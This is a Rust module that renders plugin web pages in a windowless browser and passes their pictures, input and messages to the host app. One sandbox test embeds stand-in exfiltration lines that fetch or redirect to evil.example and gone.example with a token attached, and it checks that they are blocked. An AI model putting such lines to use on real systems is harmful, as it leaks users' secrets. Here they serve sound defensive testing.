//! A plugin's own web page: a browser without a window draws it, and this
//! passes on its pictures, and what's done in them.

use std::sync::mpsc::{self, Receiver, Sender};
use std::sync::{Arc, Mutex};

use base64::Engine;
use base64::engine::general_purpose::STANDARD;
use image::{DynamicImage, ImageFormat};
use serde::Deserialize;
use serde_json::{Value, json};

use super::guard::{Guard, Way};
use super::tab::Tab;
use crate::extensions::lock;
use crate::extensions::reach::Reach;
use crate::util::{Error, Result};

/// What Seanime gives such pages: a channel to their plugin. The bars they
/// scroll with don't stand out, unless the page has its own.
const BRIDGE: &str = "<script>(() => {
    const listeners = {}, send = message => sendToSabiko(JSON.stringify(message))
    window.webview = { channel: {
        on: (name, listener) => void (listeners[name] ??= []).push(listener),
        send: (name, payload) => send({ name: String(name), payload }),
    } }
    window.receiveFromSabiko = (name, payload) => {
        for (const listener of listeners[name] ?? []) {
            try { listener(payload) } catch (e) { console.error(e) }
        }
    }
    addEventListener('load', () => send({ loaded: true }))
})()</script><style>html { scrollbar-width: thin; scrollbar-color: #8888 transparent }</style>";

/// The same for a page in another page: that passes on what's sent.
/// It can't open sites by itself, and has Sabiko's page do that. What it may
/// not load is told too.
const FRAME: &str = "<script>
    const sendToSabiko = message => parent.postMessage(message, '*')
    addEventListener('message', event => {
        if (event.source === parent) window.receiveFromSabiko(event.data.name, event.data.payload)
    })
    window.open = url => {
        try { sendToSabiko(JSON.stringify({ open: new URL(url, document.baseURI).href })) } catch {}
        return null
    }
    addEventListener('click', event => {
        const link = event.target.closest?.('a[href][target]')
        if (!link || event.defaultPrevented || link.target === '_self') return
        event.preventDefault()
        window.open(link.href)
    })
    addEventListener('securitypolicyviolation', event => sendToSabiko(JSON.stringify({ blocked: event.blockedURI })))
</script>";

/// A plugin's page, for a frame in Sabiko's own page.
pub fn in_frame(html: &str) -> String {
    put_in(html, &format!("{FRAME}{BRIDGE}"))
}

/// How a page is shown.
#[derive(Debug, Clone, Copy, PartialEq)]
pub struct Looks {
    /// In points.
    pub size: [u32; 2],
    /// Pixels for each of them.
    pub scale: f32,
    /// Where the page has no color of its own.
    pub ground: [u8; 3],
}

/// What came of a page.
#[derive(Debug)]
pub enum News {
    /// There's a new picture of it, or it couldn't be shown.
    Drawn,
    Loaded,
    /// It sent its plugin something.
    Sent {
        name: String,
        payload: Value,
    },
    /// It opened another window.
    OpenUrl(String),
    /// It couldn't load that: it may not.
    Blocked(String),
    /// What was selected.
    Copied(String),
}

/// Something done with the mouse, at a point of the page.
#[derive(Debug, Clone, Copy, PartialEq)]
pub enum Mouse {
    Down { count: u32 },
    Up { count: u32 },
    Scroll([f32; 2]),
}

/// A key, as pages know it.
#[derive(Debug, Clone, PartialEq)]
pub struct Pressed {
    pub is_down: bool,
    /// Its names: what it does, and which it is.
    pub key: String,
    pub code: String,
    /// Its number on Windows, which pages still ask for.
    pub number: u32,
    /// The bits of the keys held with it: Alt, Ctrl, Meta, Shift.
    pub held: u8,
}

enum Order {
    Load(Arc<str>),
    Show(Looks),
    /// The mouse was moved: `Shared` has where to.
    Move,
    Mouse([f32; 2], Mouse),
    Key(Pressed),
    Write(String),
    Copy {
        is_cut: bool,
    },
    Send {
        name: String,
        payload: Value,
    },
    Close,
    /// A picture came, in Base64, with the number it's answered by.
    Draw(String, i64),
    /// It opened another window, which nobody sees.
    CloseOther,
}

#[derive(Default)]
struct Shared {
    /// The last one that wasn't taken.
    picture: Mutex<Option<DynamicImage>>,
    failure: Mutex<Option<String>>,
    /// Where the mouse is, until that's told.
    mouse: Mutex<Option<[f32; 2]>>,
    /// Whether it's over something to press.
    is_on_link: Mutex<bool>,
}

/// Closes the page when it's dropped.
pub struct Page {
    orders: Sender<Order>,
    shared: Arc<Shared>,
}

impl Page {
    /// Opens one, which takes a moment: `news` hears of it from then on, on
    /// other threads. Without `runs_scripts` it only shows things. It gets no
    /// further than `reach`.
    pub fn open(
        html: Arc<str>,
        looks: Looks,
        runs_scripts: bool,
        reach: Reach,
        news: impl Fn(News) + Send + Sync + 'static,
    ) -> Result<Self> {
        let (orders, received) = mpsc::channel();
        let shared = Arc::<Shared>::default();
        let inside = Inside {
            orders: orders.clone(),
            shared: Arc::clone(&shared),
            news: Arc::new(news),
            runs_scripts,
            reach,
        };
        std::thread::Builder::new()
            .name("plugin page".to_owned())
            .spawn(move || inside.run(html, looks, received))?;
        Ok(Self { orders, shared })
    }

    fn order(&self, order: Order) {
        // One that failed listens no more.
        let _ = self.orders.send(order);
    }

    pub fn load(&self, html: Arc<str>) {
        self.order(Order::Load(html));
    }

    pub fn show(&self, looks: Looks) {
        self.order(Order::Show(looks));
    }

    pub fn move_to(&self, at: [f32; 2]) {
        if lock(&self.shared.mouse).replace(at).is_none() {
            self.order(Order::Move);
        }
    }

    pub fn mouse(&self, at: [f32; 2], what: Mouse) {
        self.order(Order::Mouse(at, what));
    }

    pub fn key(&self, key: Pressed) {
        self.order(Order::Key(key));
    }

    pub fn write(&self, text: String) {
        self.order(Order::Write(text));
    }

    /// The page tells what's selected with [`News::Copied`].
    pub fn copy(&self, is_cut: bool) {
        self.order(Order::Copy { is_cut });
    }

    pub fn send(&self, name: String, payload: Value) {
        self.order(Order::Send { name, payload });
    }

    /// The newest picture of it, once.
    pub fn picture(&self) -> Option<DynamicImage> {
        lock(&self.shared.picture).take()
    }

    pub fn failure(&self) -> Option<String> {
        lock(&self.shared.failure).clone()
    }

    pub fn is_on_link(&self) -> bool {
        *lock(&self.shared.is_on_link)
    }
}

impl Drop for Page {
    fn drop(&mut self) {
        // Its thread has a sender too, for what the browser says.
        self.order(Order::Close);
    }
}

/// The page's thread.
struct Inside {
    orders: Sender<Order>,
    shared: Arc<Shared>,
    news: Arc<dyn Fn(News) + Send + Sync>,
    runs_scripts: bool,
    reach: Reach,
}

impl Inside {
    fn run(&self, html: Arc<str>, looks: Looks, orders: Receiver<Order>) {
        let result = self.start(&html, looks).and_then(|tab| {
            for order in orders {
                if matches!(order, Order::Close) {
                    break;
                }
                self.follow(&tab, order)?;
            }
            Ok(())
        });
        if let Err(e) = result {
            *lock(&self.shared.failure) = Some(e.0);
            (self.news)(News::Drawn);
        }
    }

    fn start(&self, html: &str, looks: Looks) -> Result<Tab> {
        let news = Arc::clone(&self.news);
        let way = Way {
            reach: self.reach.clone(),
            stopped: Arc::new(move |url| news(News::Blocked(url.to_string()))),
        };
        let tab = Tab::open(false, Some(Guard::start(way)?))?;
        let (orders, news) = (self.orders.clone(), Arc::clone(&self.news));
        tab.listen(move |event, about| match event {
            "Page.screencastFrame" => {
                let picture = about["data"].as_str().unwrap_or("").to_owned();
                let number = about["sessionId"].as_i64().unwrap_or(0);
                let _ = orders.send(Order::Draw(picture, number));
            }
            "Page.windowOpen" => {
                if about["userGesture"] == true {
                    let url = about["url"].as_str().unwrap_or("");
                    news(News::OpenUrl(url.to_owned()));
                }
                let _ = orders.send(Order::CloseOther);
            }
            "Audits.issueAdded" => {
                let policy = &about["issue"]["details"]["contentSecurityPolicyIssueDetails"];
                if let Some(url) = policy["blockedURL"].as_str() {
                    news(News::Blocked(url.to_owned()));
                }
            }
            "Runtime.bindingCalled" => {
                if let Some(message) = about["payload"].as_str().and_then(read_message) {
                    news(message);
                }
            }
            _ => {}
        });
        tab.call("Audits.enable", json!({}))?;
        if self.runs_scripts {
            tab.call("Runtime.enable", json!({}))?;
            tab.call("Runtime.addBinding", json!({ "name": "sendToSabiko" }))?;
        } else {
            let off = json!({ "value": true });
            tab.call("Emulation.setScriptExecutionDisabled", off)?;
        }
        show(&tab, looks)?;
        self.load(&tab, html)?;
        Ok(tab)
    }

    fn load(&self, tab: &Tab, html: &str) -> Result<()> {
        // Nothing of what was there before stays.
        tab.call("Page.navigate", json!({ "url": "about:blank" }))?;
        let frame = tab.call("Page.getFrameTree", json!({}))?;
        let frame = &frame["frameTree"]["frame"]["id"];
        let html = if self.runs_scripts {
            put_in(html, BRIDGE)
        } else {
            html.to_owned()
        };
        let content = json!({ "frameId": frame, "html": html });
        tab.call("Page.setDocumentContent", content).map(drop)
    }

    fn follow(&self, tab: &Tab, order: Order) -> Result<()> {
        match order {
            Order::Load(html) => self.load(tab, &html)?,
            Order::Show(looks) => show(tab, looks)?,
            Order::Move => {
                let Some([x, y]) = lock(&self.shared.mouse).take() else {
                    return Ok(());
                };
                let moved = json!({ "type": "mouseMoved", "x": x, "y": y });
                tab.call("Input.dispatchMouseEvent", moved)?;
                self.look_at(tab, x, y);
            }
            Order::Mouse([x, y], what) => {
                let mut event = json!({ "x": x, "y": y });
                let mut button = |kind: &str, buttons: u8, count: u32| {
                    event["type"] = kind.into();
                    event["button"] = "left".into();
                    event["buttons"] = buttons.into();
                    event["clickCount"] = count.into();
                };
                match what {
                    Mouse::Down { count } => button("mousePressed", 1, count),
                    Mouse::Up { count } => button("mouseReleased", 0, count),
                    Mouse::Scroll([across, down]) => {
                        event["type"] = "mouseWheel".into();
                        event["deltaX"] = across.into();
                        event["deltaY"] = down.into();
                    }
                }
                tab.tell("Input.dispatchMouseEvent", event);
            }
            Order::Key(key) => tab.tell("Input.dispatchKeyEvent", key_event(&key)),
            Order::Write(text) => tab.tell("Input.insertText", json!({ "text": text })),
            Order::Copy { is_cut } => self.copy(tab, is_cut),
            Order::Send { name, payload } => {
                let (name, payload) = (Value::from(name), payload.to_string());
                let script = format!("window.receiveFromSabiko?.({name}, {payload})");
                tab.tell("Runtime.evaluate", json!({ "expression": script }));
            }
            Order::Draw(picture, number) => {
                let picture = STANDARD.decode(picture).map_err(|_| no_picture())?;
                let picture = image::load_from_memory_with_format(&picture, ImageFormat::Jpeg);
                *lock(&self.shared.picture) = Some(picture.map_err(|_| no_picture())?);
                (self.news)(News::Drawn);
                tab.tell("Page.screencastFrameAck", json!({ "sessionId": number }));
            }
            Order::CloseOther => tab.close_other()?,
            Order::Close => {}
        }
        Ok(())
    }

    /// Finds out whether what's at a point can be pressed.
    fn look_at(&self, tab: &Tab, x: f32, y: f32) {
        let script = format!(
            "(e => !!e && getComputedStyle(e).cursor === 'pointer')(document.elementFromPoint({x}, {y}))"
        );
        let is_on_link = tab.evaluate(&script).is_ok_and(|is| is == true);
        let before = std::mem::replace(&mut *lock(&self.shared.is_on_link), is_on_link);
        if before != is_on_link {
            (self.news)(News::Drawn);
        }
    }

    fn copy(&self, tab: &Tab, is_cut: bool) {
        const SELECTED: &str = "(e => typeof e?.selectionStart === 'number'
            ? e.value.slice(e.selectionStart, e.selectionEnd)
            : String(getSelection()))(document.activeElement)";
        // A page that can't be asked has nothing selected.
        let text = tab.evaluate(SELECTED).unwrap_or_default();
        let Some(text) = text.as_str().filter(|text| !text.is_empty()) else {
            return;
        };
        (self.news)(News::Copied(text.to_owned()));
        if is_cut {
            let delete = json!({ "type": "rawKeyDown", "commands": ["delete"] });
            tab.tell("Input.dispatchKeyEvent", delete);
        }
    }
}

fn no_picture() -> Error {
    Error::new("The browser made no picture.")
}

/// A page with something more at the start of its head.
fn put_in(html: &str, more: &str) -> String {
    let lower = html.to_ascii_lowercase();
    let head = lower.match_indices("<head").find_map(|(at, _)| {
        let rest = &lower[at + 5..];
        let is_it = rest.starts_with(|c: char| c == '>' || c.is_ascii_whitespace());
        let end = rest.find('>').filter(|_| is_it)?;
        Some(at + 5 + end + 1)
    });
    let doctype = || {
        let start = lower.len() - lower.trim_start().len();
        let is_there = lower[start..].starts_with("<!doctype");
        is_there
            .then(|| lower.find('>').map(|end| end + 1))
            .flatten()
    };
    let (before, after) = html.split_at(head.or_else(doctype).unwrap_or(0));
    format!("{before}{more}{after}")
}

fn read_message(message: &str) -> Option<News> {
    #[derive(Deserialize)]
    #[serde(untagged)]
    enum Message {
        Loaded {
            #[serde(rename = "loaded")]
            _loaded: bool,
        },
        Sent {
            name: String,
            #[serde(default)]
            payload: Value,
        },
    }
    Some(match serde_json::from_str(message).ok()? {
        Message::Loaded { .. } => News::Loaded,
        Message::Sent { name, payload } => News::Sent { name, payload },
    })
}

fn show(tab: &Tab, looks: Looks) -> Result<()> {
    let [width, height] = looks.size;
    tab.resize(looks.size, looks.scale)?;
    let [r, g, b] = looks.ground;
    let ground = json!({ "color": { "r": r, "g": g, "b": b, "a": 1 } });
    tab.call("Emulation.setDefaultBackgroundColorOverride", ground)?;
    tab.call("Page.stopScreencast", json!({}))?;
    let pixels = |points: u32| (points as f32 * looks.scale).round();
    let pictures = json!({
        "format": "jpeg",
        "quality": 92,
        "maxWidth": pixels(width),
        "maxHeight": pixels(height),
    });
    tab.call("Page.startScreencast", pictures).map(drop)
}

fn key_event(key: &Pressed) -> Value {
    const CTRL: u8 = 2;
    const META: u8 = 4;
    let mut event = json!({
        "type": if key.is_down { "rawKeyDown" } else { "keyUp" },
        "key": key.key,
        "code": key.code,
        "windowsVirtualKeyCode": key.number,
        "modifiers": key.held,
    });
    // What it types comes on its own, but for this.
    if key.is_down && key.key == "Enter" {
        event["type"] = "keyDown".into();
        event["text"] = "\r".into();
    }
    if key.is_down && key.held & (CTRL | META) != 0 {
        let command = match (&*key.code, key.held & 8 != 0) {
            ("KeyA", _) => Some("selectAll"),
            ("KeyZ", false) => Some("undo"),
            ("KeyZ", true) | ("KeyY", _) => Some("redo"),
            _ => None,
        };
        if let Some(command) = command {
            event["commands"] = json!([command]);
        }
    }
    event
}

#[cfg(test)]
mod tests {
    use std::time::Duration;

    use super::*;

    #[test]
    fn puts_the_bridge_into_the_head() {
        let page = in_frame("<!doctype html><html><HEAD lang=en><title>A</title></head>");
        assert!(page.starts_with("<!doctype html><html><HEAD lang=en><script>"));
        assert!(put_in("<header>Hi</header>", BRIDGE).starts_with("<script>"));
        let page = put_in("<!DOCTYPE html><body>Hi</body>", BRIDGE);
        assert!(page.starts_with("<!DOCTYPE html><script>"));
    }

    #[test]
    fn reads_messages() {
        assert!(matches!(
            read_message(r#"{"loaded":true}"#),
            Some(News::Loaded)
        ));
        let sent = read_message(r#"{"name":"a","payload":[1]}"#);
        assert!(matches!(sent, Some(News::Sent { name, .. }) if name == "a"));
        assert!(read_message("[]").is_none());
    }

    #[test]
    #[ignore = "it starts a browser"]
    fn draws_and_talks() {
        let _alone = lock(&crate::extensions::browser::IN_USE);
        let html = "<body style='margin:0'><button style='width:100px;height:100px;cursor:pointer' \
                    onclick='webview.channel.send(\"pressed\", 1); window.open(\"https://a.example/\")'>Press</button>\
                    <script>webview.channel.on('say', said => webview.channel.send('heard', said))</script>";
        let (tell, told) = mpsc::channel();
        let looks = Looks {
            size: [300, 200],
            scale: 2.0,
            ground: [255, 0, 0],
        };
        let news = move |news| drop(tell.send(news));
        let page = Page::open(html.into(), looks, true, Reach::default(), news).unwrap();
        let wait = |is_it: &dyn Fn(&News) -> bool| loop {
            let news = told.recv_timeout(Duration::from_secs(20)).unwrap();
            assert_eq!(page.failure(), None);
            if is_it(&news) {
                break;
            }
        };
        wait(&|news| matches!(news, News::Loaded));
        page.send("say".to_owned(), "hi".into());
        wait(
            &|news| matches!(news, News::Sent { name, payload } if name == "heard" && payload == "hi"),
        );
        page.move_to([50.0, 50.0]);
        page.mouse([50.0, 50.0], Mouse::Down { count: 1 });
        page.mouse([50.0, 50.0], Mouse::Up { count: 1 });
        wait(&|news| matches!(news, News::Sent { name, .. } if name == "pressed"));
        wait(&|news| matches!(news, News::OpenUrl(url) if url == "https://a.example/"));
        assert!(page.is_on_link());
        let mut picture = None;
        for _ in 0..50 {
            picture = page.picture().or(picture);
            std::thread::sleep(Duration::from_millis(20));
        }
        let picture = picture.unwrap().to_rgb8();
        assert_eq!(picture.dimensions(), (600, 400));
        let [r, g, _] = picture.get_pixel(550, 350).0;
        assert!(r > 240 && g < 20);
        drop(page);
        super::super::close();
    }

    #[test]
    #[ignore = "it starts a browser"]
    fn reaches_only_what_it_may() {
        let _alone = lock(&crate::extensions::browser::IN_USE);
        let html = "<!doctype html><img src='https://evil.example/picture'>
            <script>
                fetch('https://evil.example/asked?token').catch(() => {})
                new Image().src = 'https://api.github.com/only-pictures'
                window.webview?.channel.on('leave', () => location.href = 'https://gone.example/?token')
            </script>";
        let reach = Reach::only(&["a.example".to_owned()]);
        let gate = crate::extensions::plugins::Gate::new(reach.clone(), Arc::default());
        for runs_scripts in [true, false] {
            let (tell, told) = mpsc::channel();
            let looks = Looks {
                size: [300, 200],
                scale: 1.0,
                ground: [0, 0, 0],
            };
            let news = move |news| drop(tell.send(news));
            let html = gate.guarded(html).into();
            let page = Page::open(html, looks, runs_scripts, reach.clone(), news).unwrap();
            let blocked = |end: &str| loop {
                let news = told.recv_timeout(Duration::from_secs(20)).expect(end);
                assert_eq!(page.failure(), None);
                if matches!(&news, News::Blocked(url) if url.contains(end)) {
                    break;
                }
            };
            blocked("evil.example/picture");
            if runs_scripts {
                blocked("evil.example/asked");
                page.send("leave".to_owned(), Value::Null);
                blocked("gone.example");
            }
        }
        super::super::close();
    }
}
